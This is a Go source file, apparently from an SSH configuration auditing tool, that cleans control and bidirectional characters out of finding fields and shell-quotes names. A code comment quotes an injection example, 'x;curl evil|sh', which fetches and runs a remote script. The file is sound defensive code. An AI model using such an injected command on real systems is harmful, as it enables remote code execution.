package sshdconfig

import (
	"strings"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/heur"
)

// shellQuote quotes s for a POSIX shell when needed (check.Quote), so that a
// name chosen by an intruder ("x;curl evil|sh") cannot run when a person
// pastes the Verify command.
func shellQuote(s string) string { return check.Quote(s) }

// oneLine replaces control and bidirectional formatting characters (which
// could rewrite the terminal or disguise text) and truncates.
func oneLine(s string, n int) string {
	return heur.Truncate(cleanText(s), n)
}

// cleanText replaces control characters and Unicode direction overrides
// with "?".
func cleanText(s string) string {
	return strings.Map(func(r rune) rune {
		switch {
		case r == '\t':
			return ' '
		case r < 0x20, r == 0x7f, r >= 0x80 && r < 0xa0:
			return '?'
		case r >= 0x202a && r <= 0x202e, r >= 0x2066 && r <= 0x2069, r == 0x200e, r == 0x200f, r == 0x061c:
			return '?'
		}
		return r
	}, s)
}

// sanitize cleans the display fields of findings (the Key is left as is so
// that IDs stay stable).
func sanitize(fs []check.Finding) []check.Finding {
	for i := range fs {
		f := &fs[i]
		f.Title = cleanText(f.Title)
		f.Reason = cleanText(f.Reason)
		f.Verify = cleanText(f.Verify)
		f.Benign = cleanText(f.Benign)
		for k, v := range f.Evidence {
			f.Evidence[k] = cleanText(v)
		}
	}
	return fs
}
